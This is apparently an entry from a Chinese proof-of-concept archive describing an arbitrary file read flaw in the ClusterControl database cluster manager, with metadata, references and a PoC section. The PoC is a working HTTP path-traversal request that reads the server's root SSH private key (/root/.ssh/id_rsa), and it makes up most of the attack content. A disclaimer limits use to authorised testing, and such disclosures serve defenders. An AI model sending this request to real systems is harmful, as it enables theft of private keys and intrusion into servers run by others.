---
title: ClusterControl存在任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: ClusterControl
published: '2024-08-01'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7739.html
biupoc_url: https://poc.biu.life/ti/18un-yCuIw6c9mES6GxZ1h6mlNCZQxD28zDAAovE2DLvf7GCEF2ZxdStedsFC7Yxwu_sNy3o823lum0aGk9dWoWFdd4uz6I
references:
- https://pentest-tools.com/vulnerabilities-exploits/cluster-control-cmon-api-directory-traversal_23003
- https://socradar.io/free-tools/cve-radar/CVE-2024-41628
- https://www.ddpoc.com/DVB-2024-7739.html
- https://github.com/adysec/POC/blob/main/wpoc/ClusterControl/ClusterControl%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/hackoadmin/POC2/blob/main/ClusterControl/ClusterControl%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
---

# ClusterControl存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/18un-yCuIw6c9mES6GxZ1h6mlNCZQxD28zDAAovE2DLvf7GCEF2ZxdStedsFC7Yxwu_sNy3o823lum0aGk9dWoWFdd4uz6I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：ClusterControl
- **收录日期**：2024-08-01
- **PoC 状态**：Public

## 描述

ClusterControl是一款专为数据库集群管理而设计的开源工具。ClusterControl存在任意文件读取漏洞，攻击者通过构造恶意请求，读取服务器任意文件内容。

## PoC

```http
# ClusterControl存在任意文件读取漏洞







## poc



```yaml

GET /../../../../../../../../..//root/.ssh/id_rsa HTTP/1.1

Host: 

Accept-Encoding: identity

User-Agent: python-urllib3/1.26.4

```



![image.png](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408011932688.png)



![image.png](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408011932059.png)
```

独立文件：[`pocs/2024/2024_clustercontrol存在任意文件读取漏洞.http`](../../pocs/2024/2024_clustercontrol存在任意文件读取漏洞.http)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/cluster-control-cmon-api-directory-traversal_23003
- https://socradar.io/free-tools/cve-radar/CVE-2024-41628
- https://www.ddpoc.com/DVB-2024-7739.html
- https://github.com/adysec/POC/blob/main/wpoc/ClusterControl/ClusterControl%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/hackoadmin/POC2/blob/main/ClusterControl/ClusterControl%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
